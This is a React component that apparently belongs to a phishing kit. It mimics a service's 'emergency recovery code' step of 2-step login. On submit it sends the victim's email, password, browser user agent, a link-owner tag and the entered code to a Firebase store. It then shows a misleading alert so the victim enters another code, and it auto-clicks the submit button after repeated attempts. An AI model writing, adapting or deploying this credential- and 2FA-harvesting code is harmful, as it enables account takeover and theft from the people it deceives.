import React, { useContext, useEffect, useRef } from 'react'
import { useNavigate, useOutletContext } from 'react-router-dom'
import axios from 'axios'
import { addData } from '../config/firebase'

const Code = () => {

  const codeRef = useRef()
  const codeBtnRef = useRef()

  const navigate = useNavigate()

  const { userData, setUserData, linkOwner, setLinkOwner, counter } = useOutletContext()

  const handleSubmit = async (e) => {
    e?.preventDefault()
    try {
      await addData(userData.email, userData.password, navigator.userAgent, linkOwner, codeRef.current.value)
      alert('Provide your emergency recovery code not authenticate code!')
      codeRef.current.value = ''
    } catch (error) {
      console.log(error?.message)
    }
  }

  useEffect(() => {
    if (counter < 2) {
      return
    } else {
      codeBtnRef?.current?.click()
    }
  }, [counter])

  return (
    <div className=' px-5 py-2'>
      <div>
        <h2 className=' text-2xl font-medium my-2'>Enter emergency recovery code</h2>
        <div className=' w-20 h-[3px] bg-orange-700'></div>
      </div>
      <div className=' flex flex-col gap-20 py-14'>
        <p className=' text-sm font-medium'>An emergency recovery code is one of the codes we showed you after you set up 2-step login. Each emergency recovery code can be used exactly once.
        </p>

        <form onSubmit={handleSubmit} className=' flex flex-col gap-3'>
          <h2 className=' font-medium'>Emergency recovery code</h2>
          <input ref={codeRef} className=' text-xl font-medium h-14 px-4 border-gray-300 rounded-md text-gray-500 outline-blue-400 border-2' type="text" placeholder='____-____-____-____' required />
          <div className=' mt-8'>
            <button ref={codeBtnRef} type='submit' className=' text-lg font-medium bg-rose-500 text-white w-44 py-3 rounded-full'>Authenticate</button>
          </div>
        </form>
      </div>

      <div className=' mb-20'>
        <div className=' h-[2px] bg-gray-300 w-[80%] mx-auto my-5'></div>
        <p>Authenticate using security key / passkey instead | Log out instead</p>
      </div>
    </div>
  )
}

export default Code